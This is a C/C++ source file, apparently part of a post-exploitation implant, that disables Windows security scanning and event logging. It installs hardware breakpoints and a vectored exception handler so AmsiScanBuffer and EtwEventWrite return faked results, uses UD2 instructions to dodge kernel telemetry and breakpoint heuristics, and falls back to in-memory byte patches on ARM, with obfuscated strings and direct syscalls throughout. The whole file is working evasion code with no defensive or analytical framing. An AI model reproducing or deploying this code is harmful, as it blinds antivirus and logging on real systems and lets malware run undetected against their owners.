#include "AmsiPatch.h"
#include "EtwPatch.h"
#include "ProcLoader.h"
#include "ApiDefines.h"
#include "Syscalls.h"
#include "StrCrypt.h"
#include "custom_jmp.h"

//
// Hardware Breakpoint AMSI/ETW Bypass
// Sets DR0/DR1 on AmsiScanBuffer/EtwEventWrite, VEH returns fake results.
// Zero memory modification — invisible to Intel AMS page scanning.
//

typedef PVOID (NTAPI* fnRtlAddVectoredExceptionHandler)(ULONG First, PVOID Handler);
typedef BOOL  (WINAPI* fnGetThreadContext)(HANDLE hThread, LPCONTEXT lpContext);
typedef BOOL  (WINAPI* fnSetThreadContext)(HANDLE hThread, const CONTEXT* lpContext);

static PVOID g_pAmsiScanBuffer = nullptr;
static PVOID g_pEtwEventWrite  = nullptr;
static PVOID g_hVeh            = nullptr;

extern __declspec(thread) custom_jmp_buf g_bofJmpBuf;
extern __declspec(thread) volatile BOOL g_bofExecActive;
extern __declspec(thread) volatile PVOID g_bofCodeBase;
extern __declspec(thread) volatile SIZE_T g_bofCodeSize;

static __declspec(thread) volatile BOOL g_settingHwbp = FALSE;

static LONG CALLBACK HwbpHandler(PEXCEPTION_POINTERS pExInfo)
{
    DWORD code = pExInfo->ExceptionRecord->ExceptionCode;
    PCONTEXT ctx = pExInfo->ContextRecord;

    // --- (A) UD2-based HWBP setup: sets DRs via exception context,
    //     bypassing NtSetContextThread ETW-TI telemetry (Event ID 4).
    //     Uses UD2 (EXCEPTION_ILLEGAL_INSTRUCTION) instead of INT3 to
    //     avoid bare 0xCC heuristic scans. ---
    if (code == EXCEPTION_ILLEGAL_INSTRUCTION && g_settingHwbp) {
#ifdef _WIN64
        if (g_pAmsiScanBuffer) {
            ctx->Dr0 = (ULONG_PTR)g_pAmsiScanBuffer;
            ctx->Dr7 |= (1 << 0);
            ctx->Dr7 &= ~((ULONG_PTR)0xF << 16);
        }
        if (g_pEtwEventWrite) {
            ctx->Dr1 = (ULONG_PTR)g_pEtwEventWrite;
            ctx->Dr7 |= (1 << 2);
            ctx->Dr7 &= ~((ULONG_PTR)0xF << 20);
        }
        ctx->Dr6 = 0;
        ctx->Rip += 2;
#else
        if (g_pAmsiScanBuffer) {
            ctx->Dr0 = (ULONG_PTR)g_pAmsiScanBuffer;
            ctx->Dr7 |= (1 << 0);
            ctx->Dr7 &= ~((ULONG_PTR)0xF << 16);
        }
        if (g_pEtwEventWrite) {
            ctx->Dr1 = (ULONG_PTR)g_pEtwEventWrite;
            ctx->Dr7 |= (1 << 2);
            ctx->Dr7 &= ~((ULONG_PTR)0xF << 20);
        }
        ctx->Dr6 = 0;
        ctx->Eip += 2;
#endif
        g_settingHwbp = FALSE;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    // --- HWBP trigger: AMSI/ETW single-step interception ---
    if (code == EXCEPTION_SINGLE_STEP) {
#ifdef _WIN64
        if (g_pAmsiScanBuffer && (PVOID)ctx->Rip == g_pAmsiScanBuffer) {
            ctx->Rax = 0x80004005;
            ctx->Rip = *(ULONG_PTR*)ctx->Rsp;
            ctx->Rsp += sizeof(ULONG_PTR);
            ctx->Dr0 = (ULONG_PTR)g_pAmsiScanBuffer;
            ctx->Dr7 |= (1 << 0);
            return EXCEPTION_CONTINUE_EXECUTION;
        }
        if (g_pEtwEventWrite && (PVOID)ctx->Rip == g_pEtwEventWrite) {
            ctx->Rax = 0;
            ctx->Rip = *(ULONG_PTR*)ctx->Rsp;
            ctx->Rsp += sizeof(ULONG_PTR);
            ctx->Dr1 = (ULONG_PTR)g_pEtwEventWrite;
            ctx->Dr7 |= (1 << 2);
            return EXCEPTION_CONTINUE_EXECUTION;
        }
#else
        if (g_pAmsiScanBuffer && (PVOID)ctx->Eip == g_pAmsiScanBuffer) {
            ctx->Eax = 0x80004005;
            ctx->Eip = *(ULONG_PTR*)ctx->Esp;
            ctx->Esp += sizeof(ULONG_PTR);
            ctx->Dr0 = (ULONG_PTR)g_pAmsiScanBuffer;
            ctx->Dr7 |= (1 << 0);
            return EXCEPTION_CONTINUE_EXECUTION;
        }
        if (g_pEtwEventWrite && (PVOID)ctx->Eip == g_pEtwEventWrite) {
            ctx->Eax = 0;
            ctx->Eip = *(ULONG_PTR*)ctx->Esp;
            ctx->Esp += sizeof(ULONG_PTR);
            ctx->Dr1 = (ULONG_PTR)g_pEtwEventWrite;
            ctx->Dr7 |= (1 << 2);
            return EXCEPTION_CONTINUE_EXECUTION;
        }
#endif
    }

    // --- BOF crash protection: only catch faults originating IN the BOF code ---
    if (g_bofExecActive) {
        if (code == EXCEPTION_ACCESS_VIOLATION ||
            code == EXCEPTION_STACK_OVERFLOW ||
            code == EXCEPTION_ILLEGAL_INSTRUCTION ||
            code == EXCEPTION_PRIV_INSTRUCTION ||
            code == EXCEPTION_INT_DIVIDE_BY_ZERO ||
            code == EXCEPTION_ARRAY_BOUNDS_EXCEEDED) {
#ifdef _WIN64
            ULONG_PTR rip = pExInfo->ContextRecord->Rip;
#else
            ULONG_PTR rip = pExInfo->ContextRecord->Eip;
#endif
            ULONG_PTR base = (ULONG_PTR)g_bofCodeBase;
            SIZE_T sz = (SIZE_T)g_bofCodeSize;
            if (base && sz && rip >= base && rip < base + sz) {
                g_bofExecActive = FALSE;
                custom_longjmp(g_bofJmpBuf, (int)code);
            }
        }
    }

    return EXCEPTION_CONTINUE_SEARCH;
}

static BOOL InstallVeh()
{
    if (g_hVeh)
        return TRUE;

    fnRtlAddVectoredExceptionHandler pAddVeh = (fnRtlAddVectoredExceptionHandler)
        GetSymbolAddress((HANDLE)SysModules->Ntdll,
            Djb2A((PUCHAR)XORSTR("RtlAddVectoredExceptionHandler")));

    if (!pAddVeh)
        return FALSE;

    g_hVeh = pAddVeh(1, (PVOID)HwbpHandler);
    return g_hVeh != nullptr;
}

static BOOL SetHwBreakpoints()
{
    if (!g_pAmsiScanBuffer && !g_pEtwEventWrite)
        return FALSE;

    g_settingHwbp = TRUE;
    __asm__ volatile (".byte 0x0F, 0x0B");

    return (g_settingHwbp == FALSE);
}

static BOOL BytePatchAmsi()
{
    if (!g_pAmsiScanBuffer) return FALSE;
    PVOID pBase = g_pAmsiScanBuffer;
    SIZE_T sz = 6;
    ULONG oldPr = 0;
    NTSTATUS st = Sys_NtProtectVirtualMemory((HANDLE)-1, &pBase, &sz, PAGE_READWRITE, &oldPr);
    if (st != 0) return FALSE;
    BYTE patch[] = { 0xB8, 0x05, 0x40, 0x00, 0x80, 0xC3 };
    memcpy(g_pAmsiScanBuffer, patch, sizeof(patch));
    Sys_NtProtectVirtualMemory((HANDLE)-1, &pBase, &sz, oldPr, &oldPr);
    return TRUE;
}

static BOOL BytePatchEtw()
{
    if (!g_pEtwEventWrite) return FALSE;
    PVOID pBase = g_pEtwEventWrite;
    SIZE_T sz = 4;
    ULONG oldPr = 0;
    NTSTATUS st = Sys_NtProtectVirtualMemory((HANDLE)-1, &pBase, &sz, PAGE_READWRITE, &oldPr);
    if (st != 0) return FALSE;
    BYTE patch[] = { 0x33, 0xC0, 0xC3, 0x90 };
    memcpy(g_pEtwEventWrite, patch, sizeof(patch));
    Sys_NtProtectVirtualMemory((HANDLE)-1, &pBase, &sz, oldPr, &oldPr);
    return TRUE;
}

void PatchAmsi()
{
    HMODULE hAmsi = (HMODULE)GetModuleAddress(HASH_LIB_AMSI);
    if (!hAmsi) {
        hAmsi = ApiWin->LoadLibraryA(XORSTR("amsi.dll"));
        if (!hAmsi)
            return;
    }

    g_pAmsiScanBuffer = GetSymbolAddress((HANDLE)hAmsi, HASH_FUNC_AMSISCANBUFFER);
    if (!g_pAmsiScanBuffer)
        return;

    if (IsRunningOnArm()) {
        BytePatchAmsi();
        return;
    }

    if (!InstallVeh())
        return;

    SetHwBreakpoints();
}

void PatchEtw()
{
    g_pEtwEventWrite = GetSymbolAddress(
        (HANDLE)SysModules->Ntdll, HASH_FUNC_ETWEVENTWRITE);
    if (!g_pEtwEventWrite)
        return;

    if (IsRunningOnArm()) {
        BytePatchEtw();
        return;
    }

    if (!InstallVeh())
        return;

    SetHwBreakpoints();
}

void PropagateHwbpToCurrentThread()
{
    if (!g_pAmsiScanBuffer && !g_pEtwEventWrite)
        return;
    if (IsRunningOnArm())
        return;
    SetHwBreakpoints();
}
